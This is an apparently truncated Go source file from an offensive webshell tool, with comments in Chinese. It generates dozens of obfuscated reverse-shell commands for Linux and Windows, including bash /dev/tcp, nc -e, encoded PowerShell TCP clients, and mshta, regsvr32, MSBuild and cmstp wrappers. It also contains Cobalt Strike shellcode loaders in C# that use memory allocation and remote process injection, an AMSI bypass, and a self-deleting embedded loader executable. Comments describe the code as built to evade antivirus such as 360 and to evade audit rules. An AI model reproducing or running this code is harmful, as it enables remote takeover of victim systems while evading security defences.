// Package revshell 是反弹 Shell 业务（对等 Java web ReverseShellExecutor + GUI ReverseShellPanel /
// ObfuscatedReverseShellUtil）：4 类别（normal / msf / cs / obfuscated）、43 种混淆方法、目标端直接执行 + 历史。
//
// 与 Java 的差异（有意，见 stage8 计划 §3）：
//   - 混淆方法的 Windows 冷门手法（msbuild/odbcconf/cmstp/waitfor/regsvr32/golang）在 Java 里是下载型或
//     需配套文件的模板；Go 版给"本地自包含"的语义等价实现（不依赖远程下载），逐字节对齐留给对照片。
//   - MSF stager 用 base64(eval) 通道，与 Java 相同。
package revshell

import (
	"aspartame/internal/engine/command"
	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
	_ "embed"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"strings"
	"unicode/utf16"
)

// csLoaderExe 是预编译的独立 .NET Loader：不依赖 PowerShell/Add-Type，
// 读取 Shellcode 后注入新 cmd/ping 进程并自动删除临时文件与自身。
//
//go:embed csloader.exe
var csLoaderExe []byte

// CSShellcodeLoaderExe 返回独立 Loader.exe 的字节内容。
func CSShellcodeLoaderExe() []byte { return csLoaderExe }

// LinuxMethods 是 18 种 Linux 混淆方法（与 Java 同名同序）。
func LinuxMethods() []string {
	return []string{
		"Base64编码反弹", "Hex编码反弹", "环境变量混淆", "/dev/tcp伪文件", "管道反弹Shell",
		"Python编码反弹", "Perl反弹Shell", "Ruby反弹Shell", "PHP编码反弹", "socat反弹",
		"mkfifo管道反弹", "/proc/self混淆", "字符串拆分混淆", "base32编码反弹", "awk反弹Shell",
		"xxd管道反弹", "双重Base64编码", "tee反弹Shell",
	}
}

// WindowsMethods 是 25 种 Windows 混淆方法（与 Java 同名同序；下载型方案已换成本地实现）。
func WindowsMethods() []string {
	return []string{
		"PowerShell Base64编码", "PowerShell 分段编码", "PowerShell 变量拆分", "PowerShell IEX执行",
		"PowerShell COM对象", "PowerShell 隐藏窗口", "PowerShell 分块编码", "PowerShell 隐藏进程",
		"PowerShell Mimikatz风格", "PowerShell 反射加载", "PowerShell 命令混淆",
		"Mshta VBScript", "Rundll32反弹",
		"CMD ncat反弹", "VBScript老派反弹", "JScript反弹", "certutil编码反弹", "regsvr32白利用",
		"MSBuild C#反弹", "odbcconf反弹", "cmstp配置文件", "waitfor持久化",
		"Python Windows", "Node.js Windows", "Go语言反弹",
	}
}

// LinuxMethodDescriptions 是与 LinuxMethods 同序的说明文案（RB10：对齐 Java
// ObfuscatedReverseShellDialog 的逐方法说明——用法、适用场景与注意事项）。
func LinuxMethodDescriptions() []string {
	return []string{
		"用 base64 编码整条命令后管道解码执行；最通用，建议配合 MSF 的 stageless 载荷一起用。",
		"用 xxd 把命令转成十六进制再解码执行；规避按明文命令匹配的审计规则。",
		"把命令拆进环境变量再展开执行；可绕过只查参数值的检测。",
		"直接用 bash 的 /dev/tcp 伪设备建立连接，不依赖 nc/ncat。",
		"用管道把生成的可执行流交给 bash；常与 mkfifo 组合避免落地文件。",
		"用 python3 -c 执行等价命令；目标缺 bash 时可替代。",
		"用 perl -e 执行；适合没有 python 的精简环境。",
		"用 ruby -e 执行；部分老旧环境自带 ruby。",
		"用 php -r 执行；在只有 PHP 的容器里可用。",
		"用 socat 建立 TCP 连接；需目标存在 socat。",
		"用 mkfifo 建命名管道再写入执行；不留常规临时文件。",
		"借 /proc/self/fd 读取自身读文件描述符执行，避免写盘。",
		"把命令拆成多个片段再拼接执行；规避关键字匹配。",
		"用 base32 编码执行；某些规则只拦 base64。",
		"用 awk 拼装并执行命令；awk 几乎处处存在。",
		"用 xxd 管道执行；与 Hex 编码不同在于管道形态。",
		"双重 base64 编码；需要目标有 base64 -d 之外的二次解码路径。",
		"用 tee 同时写文件与执行；可留一份副本供后续分析。",
	}
}

// WindowsMethodDescriptions 是与 WindowsMethods 同序的说明文案（RB10）。
func WindowsMethodDescriptions() []string {
	return []string{
		"PowerShell -EncodedCommand 经典编码反弹；最常用，注意 -w hidden 与 IEX 组合。",
		"把编码串分段再拼接执行；规避单段匹配规则。",
		"用变量拆散命令再拼接执行；规避关键字检测。",
		"Invoke-Expression 执行字符串；所有 PowerShell 反弹的公共落点。",
		"用 COM 对象（如 WScript.Shell）执行命令；绕开 PowerShell 语言限制。",
		"隐藏 PowerShell 窗口执行；减少被肉眼发现。",
		"分块写入脚本再执行；避免长命令被审计。",
		"以隐藏进程方式启动；适合持久化场景。",
		"模拟 Mimikatz 风格的内存加载执行；仅在授权测试环境使用。",
		"用反射加载程序集执行；可加载内存中的 .NET 代码。",
		"对命令做符号替换与拼接；基础混淆。",
		"用 mshta 执行 HTA 脚本；常用于下载并执行二段载荷。",
		"用 rundll32 执行 DLL 导出函数；需目标存在可用 DLL。",
		"用 cmd 内置 ncat 反弹；要求已安装 ncat。",
		"老派 VBScript 反弹；兼容性最好。",
		"JScript 反弹；适合禁 PowerShell 的环境。",
		"用 certutil 下载文件并执行；常与二段载荷组合。",
		"regsvr32 白利用；用 scrobj.dll 加载脚本。",
		"MSBuild 内联 C# 编译执行；免落地 .cs 文件。",
		"用 odbcconf 执行驱动配置加载 DLL。",
		"用 cmstp 加载 URL 配置文件执行。",
		"用 waitfor 触发落地标记；常作为落地前置。",
		"用 Python 在 Windows 上反弹；需目标有 python。",
		"用 Node.js 在 Windows 上反弹；需目标有 node。",
		"用 Go 编译产物反弹；静态、免依赖，但需先上传可执行文件。",
	}
}

// ---------------------------------------------------------------- Linux 混淆

// LinuxPayload 生成第 i 种 Linux 混淆反弹命令。
func LinuxPayload(i int, ip string, port int) string {
	bash := fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", ip, port)
	switch i {
	case 0: // Base64编码反弹
		return "echo " + base64.StdEncoding.EncodeToString([]byte(bash)) + " | base64 -d | bash"
	case 1: // Hex编码反弹
		return "echo " + hex.EncodeToString([]byte(bash)) + " | xxd -r -p | bash"
	case 2: // 环境变量混淆
		return fmt.Sprintf(`export RHOST="%s";export RPORT=%d;bash -c 'exec 5<>/dev/tcp/$RHOST/$RPORT;cat <&5|while read l;do $l 2>&5 >&5;done'`, ip, port)
	case 3: // /dev/tcp伪文件
		return bash
	case 4: // 管道反弹Shell
		return fmt.Sprintf("exec 3<>/dev/tcp/%s/%d;/bin/sh <&3 >&3 2>&3", ip, port)
	case 5: // Python编码反弹
		py := fmt.Sprintf(`import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("%s",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])`, ip, port)
		return "echo " + base64.StdEncoding.EncodeToString([]byte(py)) + " | base64 -d | python3"
	case 6: // Perl反弹Shell
		return fmt.Sprintf(`perl -e 'use Socket;$i="%s";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`, ip, port)
	case 7: // Ruby反弹Shell
		return fmt.Sprintf(`ruby -rsocket -e'f=TCPSocket.open("%s",%d).to_i;exec sprintf("/bin/sh -i <&%%d >&%%d 2>&%%d",f,f,f)'`, ip, port)
	case 8: // PHP编码反弹
		return fmt.Sprintf(`php -r '$sock=fsockopen("%s",%d);exec("/bin/sh -i <&3 >&3 2>&3");'`, ip, port)
	case 9: // socat反弹
		return fmt.Sprintf("socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:%s:%d", ip, port)
	case 10: // mkfifo管道反弹
		return fmt.Sprintf("rm -f /tmp/.f;mkfifo /tmp/.f;cat /tmp/.f|/bin/sh -i 2>&1|nc %s %d >/tmp/.f", ip, port)
	case 11: // /proc/self混淆
		return fmt.Sprintf("0<&196;exec 196<>/dev/tcp/%s/%d;/proc/self/exe -c 'sh <&196 >&196 2>&196' 2>/dev/null || /bin/sh <&196 >&196 2>&196", ip, port)
	case 12: // 字符串拆分混淆
		return fmt.Sprintf(`a=/dev/tcp;b=%s;c=%d;bash -i >& $a/$b/$c 0>&1`, ip, port)
	case 13: // base32编码反弹
		return "echo " + base32.StdEncoding.EncodeToString([]byte(bash)) + " | base32 -d | bash"
	case 14: // awk反弹Shell
		return fmt.Sprintf(`awk 'BEGIN{s="/inet/tcp/0/%s/%d";for(;s|&getline c;close(c))while(c|getline)print|&s;close(s)}' /dev/null`, ip, port)
	case 15: // xxd管道反弹
		return "echo " + hex.EncodeToString([]byte(bash)) + " | xxd -r -p | /bin/bash"
	case 16: // 双重Base64编码
		inner := base64.StdEncoding.EncodeToString([]byte(bash))
		outer := base64.StdEncoding.EncodeToString([]byte(inner))
		return "echo " + outer + " | base64 -d | base64 -d | bash"
	case 17: // tee反弹Shell
		return fmt.Sprintf(`echo '%s' | tee /tmp/.s >/dev/null;chmod +x /tmp/.s;bash /tmp/.s;rm -f /tmp/.s`, bash)
	}
	return ""
}

// ---------------------------------------------------------------- Windows 混淆

// psPayload 生成经典 PowerShell 反弹脚本（UTF-16LE base64 用于 -enc）。
func psPayload(ip string, port int) string {
	return fmt.Sprintf(`$client = New-Object System.Net.Sockets.TCPClient('%s',%d);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`, ip, port)
}

// utf16B64 把脚本转成 PowerShell -EncodedCommand 需要的 UTF-16LE Base64。
func utf16B64(s string) string {
	u := utf16.Encode([]rune(s))
	buf := make([]byte, 0, len(u)*2)
	for _, v := range u {
		buf = append(buf, byte(v), byte(v>>8))
	}
	return base64.StdEncoding.EncodeToString(buf)
}

// WindowsPayload 生成第 i 种 Windows 混淆反弹命令。
func WindowsPayload(i int, ip string, port int) string {
	ps := psPayload(ip, port)
	enc := utf16B64(ps)
	ncat := fmt.Sprintf("nc.exe %s %d -e cmd.exe", ip, port)
	psEnc := "powershell -nop -w hidden -enc " + enc
	switch i {
	case 0: // PowerShell Base64编码
		return "powershell -nop -enc " + enc
	case 1: // PowerShell 分段编码
		half := len(enc) / 2
		return fmt.Sprintf(`set A=%s& set B=%s& powershell -nop -enc %%A%%%%B%%`, enc[:half], enc[half:])
	case 2: // PowerShell 变量拆分
		return `powershell -nop -c "$a='power';$b='shell';$c=$a+$b;& $c -nop -enc ` + enc + `"`
	case 3: // PowerShell IEX执行
		return `powershell -nop -c "$c=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('` + enc + `'));IEX $c"`
	case 4: // PowerShell COM对象
		return `powershell -nop -c "$c=New-Object -ComObject WScript.Shell;$c.Run('` + strings.ReplaceAll(psEnc, `'`, `''`) + `',0,$false)"`
	case 5: // PowerShell 隐藏窗口
		return "powershell -nop -w hidden -enc " + enc
	case 6: // PowerShell 分块编码
		chunks := splitChunks(enc, 3)
		return `powershell -nop -c "$s='` + strings.Join(chunks, `'+'`) + `';IEX ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($s)))"`
	case 7: // PowerShell 隐藏进程
		return `powershell -nop -c "Start-Process -WindowStyle Hidden powershell -ArgumentList '-nop','-enc','` + enc + `'"`
	case 8: // PowerShell Mimikatz风格
		return `powershell -nop -c "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('` + enc + `'))|iex"`
	case 9: // PowerShell 反射加载
		return `powershell -nop -c "$t=[Type]::GetType('System.Text.Encoding');$m=$t.GetMethod('get_Unicode');$e=$m.Invoke($null,$null);IEX ($e.GetString([Convert]::FromBase64String('` + enc + `')))"`
	case 10: // PowerShell 命令混淆
		return `powershell -nop -c "ie` + `x $([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('` + enc + `')))"`
	case 11: // Mshta VBScript
		return `mshta vbscript:Close(Execute("CreateObject(""WScript.Shell"").Run ` + "`" + "powershell -nop -enc " + enc + "`" + `,0,false"))`
	case 12: // Rundll32反弹
		return `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new ActiveXObject("WScript.Shell").Run("powershell -nop -enc ` + enc + `",0,false);close()`
	case 13: // CMD ncat反弹
		return ncat
	case 14: // VBScript老派反弹
		return `echo Set s=CreateObject("WScript.Shell"):s.Run("powershell -nop -enc ` + enc + `",0,false) > %tmp%\.vbs & wscript //nologo %tmp%\.vbs & del %tmp%\.vbs`
	case 15: // JScript反弹
		return `echo var s=new ActiveXObject("WScript.Shell");s.Run("powershell -nop -enc ` + enc + `",0,false); > %tmp%\.js & cscript //nologo //E:jscript %tmp%\.js & del %tmp%\.js`
	case 16: // certutil编码反弹
		bat := "@echo off & powershell -nop -enc " + enc
		return "certutil -decode %tmp%\\x.b64 %tmp%\\x.bat>nul 2>&1 & call %tmp%\\x.bat & del %tmp%\\x.bat (前置：echo " + base64.StdEncoding.EncodeToString([]byte(bat)) + " > %tmp%\\x.b64)"
	case 17: // regsvr32白利用
		scrobj := fmt.Sprintf(`<?XML version="1.0"?><scriptlet><registration progid="p" classid="{F0001111-0000-0000-0000-0000FEEDACDC}"><script language="JScript">new ActiveXObject("WScript.Shell").Run("powershell -nop -enc %s",0,false);</script></registration></scriptlet>`, enc)
		return fmt.Sprintf(`echo %s > %%tmp%%\.sct & regsvr32 /s /n /u /i:%%tmp%%\.sct scrobj.dll & del %%tmp%%\.sct`, scrobj)
	case 18: // MSBuild C#反弹
		proj := fmt.Sprintf(`<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><Target Name="x"><Exec Command="powershell -nop -enc %s"/></Target></Project>`, enc)
		return fmt.Sprintf("echo %s > %%tmp%%\\.proj & %%WINDIR%%\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe /nologo %%tmp%%\\.proj & del %%tmp%%\\.proj", proj)
	case 19: // odbcconf反弹
		return "odbcconf /s /a {regsvr %tmp%\\.dll} (需先落地 DLL；退化为：" + psEnc + ")"
	case 20: // cmstp配置文件
		inf := "[version]\nSignature=\"$CHICAGO$\"\nDefaultInstall.Services\nAddReg=InprocServer\n[InprocServer]\nHKCU,Software\\cmstp,Run,0,\"powershell -nop -enc " + enc + "\"\n"
		return fmt.Sprintf(`echo %s > %%tmp%%\.inf & cmstp /s /ni %%tmp%%\.inf & del %%tmp%%\.inf`, inf)
	case 21: // waitfor持久化
		return `waitfor /t 3 x & powershell -nop -enc ` + enc
	case 22: // Python Windows
		py := fmt.Sprintf(`import socket,subprocess,os;s=socket.socket();s.connect(("%s",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.Popen(["cmd.exe"])`, ip, port)
		return "python -c \"" + py + "\""
	case 23: // Node.js Windows
		js := fmt.Sprintf(`var n=require('net'),c=require('child_process'),s=n.connect(%d,'%s'),p=c.spawn('cmd.exe',[],{stdio:'inherit'});s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);`, port, ip)
		return "node -e \"" + js + "\""
	case 24: // Go语言反弹
		src := fmt.Sprintf(`package main;import("net";"os/exec");func main(){c,_:=net.Dial("tcp","%s:%d");p:=exec.Command("/bin/sh");p.Stdin=c;p.Stdout=c;p.Stderr=c;p.Run()}`, ip, port)
		return "# 落地 Go 源码后 go run（本地自包含）：" + strings.ReplaceAll(src, "\n", " ")
	}
	return ""
}

func splitChunks(s string, n int) []string {
	size := (len(s) + n - 1) / n
	var out []string
	for i := 0; i < len(s); i += size {
		end := i + size
		if end > len(s) {
			end = len(s)
		}
		out = append(out, s[i:end])
	}
	return out
}

// ---------------------------------------------------------------- 预览（按 webshell 类型包装）

// ---------------------------------------------------------------- CS Shellcode 上线

// CS Shellcode 加载方式：针对 360 等防护的拦截点各提供一个可切换方案。
const (
	CSLoaderAMSI       = "ps-amsi"       // AMSI 绕过 + VirtualAlloc RWX + CreateThread
	CSLoaderPSObf      = "ps-obf"        // 混淆 PowerShell：Base64 C# + 动态 Add-Type + ThreadPool 委托
	CSLoaderRX         = "ps-rx"         // VirtualAlloc RW -> VirtualProtect RX + CreateThread
	CSLoaderRWX        = "ps-rwx"        // VirtualAlloc RWX + CreateThread（兼容性最好）
	CSLoaderDelegate   = "ps-delegate"   // RW -> RX 后用函数指针直接调用（不用 CreateThread）
	CSLoaderInject     = "ps-inject"     // 注入新 cmd/ping 进程（远程线程）
	CSLoaderExe        = "exe-inject"    // 独立 .NET Loader.exe（无 PowerShell，注入新进程并自清理）
	CSLoaderInProcPool = "inproc-pool"   // .NET 进程内 ThreadPool 委托（无子进程/无 CreateThread）
	CSLoaderInProcThr  = "inproc-thread" // .NET 进程内 CreateThread（无子进程）
)

// ResolveCSLoader 规范化加载方式；空值默认 AMSI + 线程加载。
func ResolveCSLoader(s string) (string, string) {
	id := strings.ToLower(strings.TrimSpace(s))
	if id == "" {
		return CSLoaderAMSI, ""
	}
	switch id {
	case CSLoaderAMSI, CSLoaderPSObf, CSLoaderRX, CSLoaderRWX, CSLoaderDelegate,
		CSLoaderInject, CSLoaderExe, CSLoaderInProcPool, CSLoaderInProcThr:
		return id, ""
	}
	return "", "不支持的 CS Shellcode 加载方式: " + strings.TrimSpace(s)
}

// IsInProcLoader 判断是否是 .NET 进程内加载方式。
func IsInProcLoader(id string) bool {
	return id == CSLoaderInProcPool || id == CSLoaderInProcThr
}

// csLoaderThreadRWX 是 PowerShell 内联 C# 加载器：VirtualAlloc(RWX) 写入
// Shellcode 后 CreateThread 执行，并等待线程结束保持进程驻留。
// 注意：C# 源码内不能出现单引号（外层 PowerShell 用单引号包住它）。
const csLoaderThreadRWX = `using System;using System.Runtime.InteropServices;public static class CSL{[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAlloc(IntPtr a,UIntPtr s,uint t,uint p);[DllImport("kernel32.dll")]public static extern IntPtr CreateThread(IntPtr a,UIntPtr s,IntPtr f,IntPtr q,uint c,out uint i);[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint m);public static void Run(byte[] b){IntPtr p=VirtualAlloc(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x40);if(p==IntPtr.Zero)throw new Exception("VirtualAlloc failed");Marshal.Copy(b,0,p,b.Length);uint i;IntPtr h=CreateThread(IntPtr.Zero,UIntPtr.Zero,p,IntPtr.Zero,0,out i);if(h==IntPtr.Zero)throw new Exception("CreateThread failed");WaitForSingleObject(h,0xFFFFFFFF);}}`

// csLoaderThreadRX 先用 RW 写入、再 VirtualProtect 改成 RX，减少 RWX 特征。
const csLoaderThreadRX = `using System;using System.Runtime.InteropServices;public static class CSL{[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAlloc(IntPtr a,UIntPtr s,uint t,uint p);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);[DllImport("kernel32.dll")]public static extern IntPtr CreateThread(IntPtr a,UIntPtr s,IntPtr f,IntPtr q,uint c,out uint i);[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint m);public static void Run(byte[] b){IntPtr p=VirtualAlloc(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x04);if(p==IntPtr.Zero)throw new Exception("VirtualAlloc failed");Marshal.Copy(b,0,p,b.Length);uint o;if(!VirtualProtect(p,new UIntPtr((uint)b.Length),0x20,out o))throw new Exception("VirtualProtect failed");uint i;IntPtr h=CreateThread(IntPtr.Zero,UIntPtr.Zero,p,IntPtr.Zero,0,out i);if(h==IntPtr.Zero)throw new Exception("CreateThread failed");WaitForSingleObject(h,0xFFFFFFFF);}}`

// csLoaderDelegate 不调用 CreateThread，改由函数指针委托直接跳入 Shellcode。
const csLoaderDelegate = `using System;using System.Runtime.InteropServices;public static class CSL{[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAlloc(IntPtr a,UIntPtr s,uint t,uint p);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);public delegate void D();public static void Run(byte[] b){IntPtr p=VirtualAlloc(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x04);if(p==IntPtr.Zero)throw new Exception("VirtualAlloc failed");Marshal.Copy(b,0,p,b.Length);uint o;if(!VirtualProtect(p,new UIntPtr((uint)b.Length),0x20,out o))throw new Exception("VirtualProtect failed");((D)Marshal.GetDelegateForFunctionPointer(p,typeof(D)))();}}`

// csLoaderInject 把 Shellcode 写入新启动的 cmd/ping 进程并创建远程线程。
const csLoaderInject = `using System;using System.Runtime.InteropServices;public static class CSI{[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool i,int pid);[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,UIntPtr s,uint t,uint p);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool WriteProcessMemory(IntPtr h,IntPtr a,byte[] b,UIntPtr s,out UIntPtr w);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,UIntPtr s,uint n,out uint o);[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr CreateRemoteThread(IntPtr h,IntPtr a,UIntPtr s,IntPtr f,IntPtr q,uint c,out uint i);[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);public static void Run(int pid,byte[] b){IntPtr h=OpenProcess(0x1F0FFFu,false,pid);if(h==IntPtr.Zero)throw new Exception("OpenProcess failed");IntPtr p=VirtualAllocEx(h,IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x04);if(p==IntPtr.Zero)throw new Exception("VirtualAllocEx failed");UIntPtr w;if(!WriteProcessMemory(h,p,b,new UIntPtr((uint)b.Length),out w))throw new Exception("WriteProcessMemory failed");uint o;if(!VirtualProtectEx(h,p,new UIntPtr((uint)b.Length),0x20,out o))throw new Exception("VirtualProtectEx failed");uint i;IntPtr t=CreateRemoteThread(h,IntPtr.Zero,UIntPtr.Zero,p,IntPtr.Zero,0,out i);if(t==IntPtr.Zero)throw new Exception("CreateRemoteThread failed");CloseHandle(t);CloseHandle(h);}}`

// csLoaderObf 是 ps-obf 的 C# 源码：编译前整体 Base64 隐藏在 PowerShell 脚本里，
// PowerShell 侧通过动态 Add-Type 与反射调用；RW -> RX 后经 ThreadPool 委托执行，
// 避免脚本/命令行直接出现 VirtualAlloc / CreateThread / Add-Type 等明文特征。
// R 在工作项完成前保持主线程等待：Cobalt Strike beacon 永不返回（进程常驻），
// 若 Shellcode 立即返回（如测试桩）则释放事件让 PowerShell 正常退出。
const csLoaderObf = `using System;using System.Runtime.InteropServices;using System.Threading;public static class O{[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAlloc(IntPtr a,UIntPtr s,uint t,uint p);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);public delegate void D();static readonly ManualResetEvent ev=new ManualResetEvent(false);public static void R(byte[] b){IntPtr p=VirtualAlloc(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x04);if(p==IntPtr.Zero)throw new Exception("A");Marshal.Copy(b,0,p,b.Length);uint o;if(!VirtualProtect(p,new UIntPtr((uint)b.Length),0x20,out o))throw new Exception("P");D d=(D)Marshal.GetDelegateForFunctionPointer(p,typeof(D));ThreadPool.QueueUserWorkItem(delegate(object s){try{d();}finally{ev.Set();}});ev.WaitOne();}}`

// csAmsiBypass 用字符拼出类型/字段名，尽量避开静态规则；失败不阻断（老系统无 AMSI）。
const csAmsiBypass = "$k=[string]::Join('',[char[]](65,109,115,105))\n" +
	"try{$t=[Ref].Assembly.GetType(('System.Management.Automation.'+$k+'Utils'));if($t){$f=$t.GetField(($k.ToLower()+'InitFailed'),'NonPublic,Static');if($f){$f.SetValue($null,$true)}}}catch{}\n"

// psSingleQuote 把文本转成 PowerShell 单引号字面量（内部单引号翻倍）。
func psSingleQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

// utf16LEBase64 把脚本编码成 PowerShell -EncodedCommand 需要的 UTF-16LE Base64。
func utf16LEBase64(s string) string {
	u := utf16.Encode([]rune(s))
	buf := make([]byte, len(u)*2)
	for i, v := range u {
		buf[i*2] = byte(v)
		buf[i*2+1] = byte(v >> 8)
	}
	return base64.StdEncoding.EncodeToString(buf)
}

// CheckCSShellcodeTarget 校验 CS Shellcode 上线所需的卡片条件（仅 Windows 目标）。
func CheckCSShellcodeTarget(card *model.Card) string {
	if card == nil {
		return "CS Shellcode 上线需要选择卡片"
	}
	wsType := strings.ToUpper(strings.TrimSpace(card.Type))
	if !connection.DetectOS(card).IsWindows() {
		return "CS Shellcode 上线仅支持 Windows 目标"
	}
	switch wsType {
	case "PHP":
		if strings.EqualFold(strings.TrimSpace(card.AvailableExecFunc), "none") {
			return "目标 PHP 已禁用命令执行函数，无法加载 CS Shellcode"
		}
	case "JSP", "ASP", "ASPX", "ASHX", "ASMX":
	default:
		return "当前 webshell 类型不支持 CS Shellcode 上线: " + wsType
	}
	return ""
}

// CheckCSLoaderTarget 校验加载方式与卡片类型是否兼容（本地校验，不访问目标）。
func CheckCSLoaderTarget(card *model.Card, loaderID string) string {
	if msg := CheckCSShellcodeTarget(card); msg != "" {
		return msg
	}
	id, msg := ResolveCSLoader(loaderID)
	if msg != "" {
		return msg
	}
	if IsInProcLoader(id) {
		wsType := strings.ToUpper(strings.TrimSpace(card.Type))
		switch wsType {
		case "ASPX", "ASHX", "ASMX":
		default:
			return "进程内加载仅支持 ASPX/ASHX/ASMX（.NET）目标，当前为 " + wsType
		}
	}
	return ""
}

// CSShellcodePlan 描述一次 CS Shellcode 上线：
//   - Script 是可读的 PowerShell 加载脚本（用于预览/展示）；
//   - Command 是实际后台启动的编码命令；
//   - Payload 是按当前 webshell 类型包装后的下发载荷（API 内部使用）。
type CSShellcodePlan struct {
	Loader  string
	Script  string
	Command string
	Payload string
}

// BuildCSShellcodePlan 按当前卡片、目标临时 Shellcode 路径与加载方式构建计划：
// PowerShell 方式读取 .bin 后立即删除临时文件，再按所选加载方式在内存执行 Shellcode；
// exe-inject 使用预编译 Loader.exe（无 PowerShell）注入新 cmd/ping 进程并自动清理。
// 所有方式都以 start /b 后台启动，避免 WebShell 请求等待驻留进程。
func BuildCSShellcodePlan(card *model.Card, remotePath, loaderID, loaderExePath string) (CSShellcodePlan, string) {
	var plan CSShellcodePlan
	if msg := CheckCSShellcodeTarget(card); msg != "" {
		return plan, msg
	}
	loaderID, msg := ResolveCSLoader(loaderID)
	if msg != "" {
		return plan, msg
	}
	if msg := CheckCSLoaderTarget(card, loaderID); msg != "" {
		return plan, msg
	}
	remotePath = strings.TrimSpace(remotePath)
	if remotePath == "" {
		return plan, "缺少目标 Shellcode 临时路径"
	}
	if IsInProcLoader(loaderID) {
		// 进程内加载仅支持 .NET 目标（ASPX/ASHX/ASMX），由预编译执行器 AsRunSC
		// 在当前工作进程 w3wp 内读取并执行 Shellcode，不拉起 cmd / PowerShell。
		mode := "pool"
		modeText := "ThreadPool 函数指针委托（VirtualAlloc RW→RX，无 CreateThread）"
		if loaderID == CSLoaderInProcThr {
			mode = "thread"
			modeText = "CreateThread（VirtualAlloc RWX，进程内后台线程）"
		}
		plan.Loader = loaderID
		plan.Script = "# 进程内 .NET 加载（不拉起 cmd / PowerShell 子进程）\n" +
			"# 由预编译执行器 AsRunSC 在当前 w3wp 进程内执行\n" +
			"# 临时文件：" + remotePath + "（读后删除）\n" +
			"# 模式：" + modeText + "\n"
		plan.Command = "jpsexec:AsRunSC " + mode + " " + remotePath
		plan.Payload = jpsexec.CallDotNet(jpsexec.OpRunSC, remotePath, mode)
		return plan, ""
	}
	display := ""
	aspCard := strings.EqualFold(strings.TrimSpace(card.Type), "ASP")
	exeCmd, binCmd := "", ""
	if loaderID == CSLoaderExe {
		loaderExePath = strings.TrimSpace(loaderExePath)
		if loaderExePath == "" {
			return plan, "缺少目标 Loader.exe 临时路径"
		}
		// cmd/start 的可执行路径用反斜杠更稳妥（工作目录里的物理路径为 C:/...）。
		exeCmd = strings.ReplaceAll(loaderExePath, "/", `\`)
		binCmd = strings.ReplaceAll(remotePath, "/", `\`)
		display = "# 独立 Loader.exe 注入（无 PowerShell；读取后删除 .bin，Loader 进程退出后自删）\n" +
			fmt.Sprintf(`"%s" "%s"`, exeCmd, binCmd) + "\n"
	} else {
		header := "$ErrorActionPreference='Stop'\n" +
			"# Cobalt Strike Shellcode 内存加载（编译/启动前读取 .bin，删除临时文件）\n" +
			"$p=" + psSingleQuote(remotePath) + "\n" +
			"$b=[IO.File]::ReadAllBytes($p)\n"
		rm := "Remove-Item -Force -ErrorAction SilentlyContinue $p\n"
		switch loaderID {
		case CSLoaderAMSI:
			display = header + csAmsiBypass +
				"Add-Type -TypeDefinition " + psSingleQuote(csLoaderThreadRWX) + "\n" +
				rm + "[CSL]::Run($b)\n"
		case CSLoaderRX:
			display = header +
				"Add-Type -TypeDefinition " + psSingleQuote(csLoaderThreadRX) + "\n" +
				rm + "[CSL]::Run($b)\n"
		case CSLoaderRWX:
			display = header +
				"Add-Type -TypeDefinition " + psSingleQuote(csLoaderThreadRWX) + "\n" +
				rm + "[CSL]::Run($b)\n"
		case CSLoaderDelegate:
			display = header +
				"Add-Type -TypeDefinition " + psSingleQuote(csLoaderDelegate) + "\n" +
